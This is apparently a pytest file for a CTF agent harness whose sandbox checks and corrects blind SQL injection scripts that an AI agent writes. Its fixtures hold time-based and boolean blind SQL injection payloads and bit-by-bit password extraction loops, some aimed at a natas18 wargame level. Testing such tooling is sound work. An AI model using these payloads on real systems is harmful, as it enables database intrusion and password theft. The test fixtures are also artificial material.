"""A script abbreviated with a comment runs and does nothing.

The knowledge snippet is capped, so a 14B model "completes" the missing middle
with `# ... the rest omitted` and the file then raises NameError or exits
silently. Naming the placeholder is what makes it fixable.
"""
from __future__ import annotations

from pathlib import Path

from ctf_harness.tools.artifact import ArtifactStore
from ctf_harness.tools.executor import SandboxExecutor
from ctf_harness.tools.workspace import Workspace


class _Caps:
    def __init__(self, blind_extraction: bool = False, timing_oracle: bool = False,
                 secret_len: int | None = None):
        self.blind_extraction = blind_extraction
        self.timing_oracle = timing_oracle
        self.secret_len = secret_len


def _write(tmp: Path, content: str, caps: _Caps | None = None) -> str:
    executor = SandboxExecutor(Workspace(tmp), ArtifactStore(tmp / "artifacts", "R-test"),
                               None, None)  # type: ignore[arg-type]
    if caps is not None:
        executor.set_capabilities(caps)
    return executor.execute("workspace.write", {"path": "blind.py", "content": content}).result.summary


def test_an_omitted_middle_is_named(tmp_path: Path):
    summary = _write(tmp_path, "import urllib.request\n# ... [其余内容省略，完整脚本见 workspace 写入]\n")
    assert "write_hint" in summary and "省略占位" in summary


def test_a_complete_script_is_not_nagged(tmp_path: Path):
    summary = _write(tmp_path, "import urllib.request\nprint('PASSWORD: abc')\n")
    assert "write_hint" not in summary


def test_an_ordinary_ellipsis_in_prose_is_not_a_stub(tmp_path: Path):
    summary = _write(tmp_path, "print('waiting...')\nprint('done')\n")
    assert "write_hint" not in summary


LOOP = '''
def char_at(pos):
    low, high = 0x20, 0x7e
    while low < high:
        mid = (low + high) // 2
        if probe(f"ORD(SUBSTRING(password,{pos},1)) > {mid}"):
            low = mid + 1
        else:
            high = mid
    return chr(low)
'''

LINEAR_SCAN = """
import urllib.request
def probe(cond):
    return cond
password = ""
for pos in range(1, 33):
    for bit in range(256):
        if probe(f"ASCII(SUBSTRING(password,{pos},1)) = {bit}"):
            password += chr(bit)
            break
print("PASSWORD:", password)
"""


def test_a_linear_scan_script_is_told_to_binary_search(tmp_path: Path):
    summary = _write(tmp_path, LINEAR_SCAN)
    assert "write_hint" in summary and "按位二分" in summary


def test_a_binary_search_script_is_not_nagged(tmp_path: Path):
    summary = _write(tmp_path, """
import urllib.request
def char_at(pos):
    low, high = 0x20, 0x7e
    while low < high:
        mid = (low + high) // 2
        if probe(f"ORD(SUBSTRING(password,{pos},1)) > {mid}"):
            low = mid + 1
        else:
            high = mid
    return chr(low)
print("PASSWORD:", "".join(char_at(p) for p in range(1, 33)))
""")
    assert "逐个候选值试" not in summary


LIKE_SCAN = """
import urllib.request
def probe(cond):
    return cond
""" + LOOP + """
password = ""
for pos in range(1, 33):
    for c in range(32, 127):
        if probe("password LIKE '" + password + chr(c) + "%'"):
            password += chr(c)
            break
print("PASSWORD:", password)
"""

TINY_TIMEOUT = """
import time, urllib.request
def probe(cond):
    payload = '" OR (SELECT SLEEP(2) FROM users WHERE %s) -- -' % cond
    start = time.time()
    try:
        urllib.request.urlopen(urllib.request.Request(URL, data=...), timeout=3).read()
    except Exception:
        return False
    return (time.time() - start) > 2.0
""" + LOOP + """
print("PASSWORD:", "".join(char_at(p) for p in range(1, 33)))
"""


def test_a_like_prefix_scan_is_told_to_use_ord_substring(tmp_path: Path):
    # The fixture also carries a correct binary search, so the accurate
    # diagnostic is the linear-scan one: the LIKE loop still scans 95 values.
    summary = _write(tmp_path, LIKE_SCAN)
    assert "逐个候选值试" in summary and "ORD(SUBSTRING" in summary


def test_a_timeout_shorter_than_the_sleep_is_called_out(tmp_path: Path):
    summary = _write(tmp_path, TINY_TIMEOUT)
    assert "timeout=3" in summary and "太小了" in summary


WRONG_QUOTE = """
import time, urllib.request
def probe(cond):
    payload = f"natas18' AND IF({cond}, SLEEP(2), 0) -- -"
    start = time.time()
    urllib.request.urlopen(urllib.request.Request(URL, data=...), timeout=60).read()
    return (time.time() - start) > 2.0
""" + LOOP + """
print("PASSWORD:", "".join(char_at(p) for p in range(1, 33)))
"""

LOW_THRESHOLD = """
import time, urllib.request
threshold = 0.5
def probe(cond):
    payload = '" OR (SELECT SLEEP(2) FROM users WHERE %s) -- -' % cond
    start = time.time()
    urllib.request.urlopen(urllib.request.Request(URL, data=...), timeout=60).read()
    return (time.time() - start) > threshold
""" + LOOP + """
print("PASSWORD:", "".join(char_at(p) for p in range(1, 33)))
"""


def _write_with_quote(tmp: Path, content: str, quote: str) -> str:
    executor = SandboxExecutor(Workspace(tmp), ArtifactStore(tmp / "artifacts", "R-test"),
                               None, None)  # type: ignore[arg-type]
    executor.set_target_fact("sql_quote", quote)
    return executor.execute("workspace.write", {"path": "blind.py", "content": content}).result.summary


def test_a_payload_that_never_closes_the_quote_is_called_out(tmp_path: Path):
    summary = _write_with_quote(tmp_path, WRONG_QUOTE, '"')
    assert "引号" in summary and "永远不会睡" in summary


def test_a_payload_that_opens_with_the_right_quote_is_not_nagged(tmp_path: Path):
    good = ('Q = \'"\'\n'
            'payload = f"{Q} OR (SELECT SLEEP(2) FROM users '
            "WHERE username='{t}' AND {c}) -- -\"\n")
    summary = _write_with_quote(tmp_path, good, '"')
    assert "引号" not in summary


def test_a_threshold_below_the_baseline_is_called_out(tmp_path: Path):
    summary = _write(tmp_path, LOW_THRESHOLD)
    assert "比基线还小" in summary


BROKEN_FSTRING = '''
import urllib.request
def probe(cond):
    payload = f"{target_user}" OR (SELECT SLEEP(2) FROM users WHERE %s) -- -"
    return payload
'''


def test_a_script_that_does_not_compile_is_refused(tmp_path: Path):
    executor = SandboxExecutor(Workspace(tmp_path), ArtifactStore(tmp_path / "artifacts", "R-test"),
                               None, None)  # type: ignore[arg-type]
    result = executor.execute("workspace.write", {"path": "blind.py", "content": BROKEN_FSTRING})
    assert result.result.status.value == "invalid_arguments"
    assert "语法错误" in result.result.summary
    # The broken file is not left in the workspace for a later exec to run.
    assert not (tmp_path / "blind.py").exists()


def test_a_script_that_compiles_is_not_nagged(tmp_path: Path):
    summary = _write(tmp_path, "Q = '\"'\nprint(f\"{Q} OR 1=1 -- -\")\n")
    assert "语法错误" not in summary


PAYLOAD_PRINTER = '''
import base64, time, urllib.parse, urllib.request
Q = '"'
payload = f"{Q} OR (SELECT SLEEP(2) FROM users WHERE username='natas18' AND 1=1) -- -"
start = time.time()
req = urllib.request.Request(URL, data=urllib.parse.urlencode({"username": payload}).encode())
with urllib.request.urlopen(req, timeout=30) as res:
    if time.time() - start > 2.5:
        print(f"PASSWORD: {payload}")
'''


def test_a_script_without_a_position_loop_is_refused(tmp_path: Path):
    executor = SandboxExecutor(Workspace(tmp_path), ArtifactStore(tmp_path / "artifacts", "R-test"),
                               None, None)  # type: ignore[arg-type]
    executor.set_capabilities(_Caps(blind_extraction=True, secret_len=32))
    result = executor.execute("workspace.write", {"path": "blind.py", "content": PAYLOAD_PRINTER})
    assert result.result.status.value == "invalid_arguments"
    assert "没有逐位取字符的循环" in result.result.summary or "payload 本身" in result.result.summary


def test_without_the_capability_the_same_script_is_only_hinted(tmp_path: Path):
    summary = _write(tmp_path, PAYLOAD_PRINTER)
    assert "拒绝写入" not in summary


def test_a_real_extraction_script_is_accepted(tmp_path: Path):
    good = '''
import urllib.request
def char_at(pos):
    low, high = 0x20, 0x7e
    while low < high:
        mid = (low + high) // 2
        if probe(f"ORD(SUBSTRING(password,{pos},1)) > {mid}"):
            low = mid + 1
        else:
            high = mid
    return chr(low)
password = "".join(char_at(pos) for pos in range(1, 33))
print("PASSWORD:", password)
'''
    summary = _write(tmp_path, good)
    assert "拒绝写入" not in summary


SHORT_LOOP = '''
import urllib.request
def probe(cond):
    return cond
def char_at(pos):
    low, high = 0x20, 0x7e
    while low < high:
        mid = (low + high) // 2
        if probe(f"ORD(SUBSTRING(password,{pos},1)) > {mid}"):
            low = mid + 1
        else:
            high = mid
    return chr(low)
password = ""
for pos in range(1, 25):
    password += char_at(pos)
print("PASSWORD:", password)
'''


def test_a_position_loop_shorter_than_the_secret_is_refused(tmp_path: Path):
    executor = SandboxExecutor(Workspace(tmp_path), ArtifactStore(tmp_path / "artifacts", "R-test"),
                               None, None)  # type: ignore[arg-type]
    executor.set_capabilities(_Caps(blind_extraction=True, secret_len=32))
    result = executor.execute("workspace.write", {"path": "blind.py", "content": SHORT_LOOP})
    assert result.result.status.value == "invalid_arguments"
    assert "32 位" in result.result.summary and "range(1, 33)" in result.result.summary


def test_the_secret_length_comes_from_the_task(tmp_path: Path):
    # A 20-character secret is not an error: the loop simply matches it.
    summary = _write(tmp_path, SHORT_LOOP.replace("range(1, 25)", "range(1, 21)"),
                     _Caps(blind_extraction=True, secret_len=20))
    assert "拒绝写入" not in summary


def test_a_full_length_position_loop_is_accepted(tmp_path: Path):
    summary = _write(tmp_path, SHORT_LOOP.replace("range(1, 25)", "range(1, 33)"))
    assert "拒绝写入" not in summary
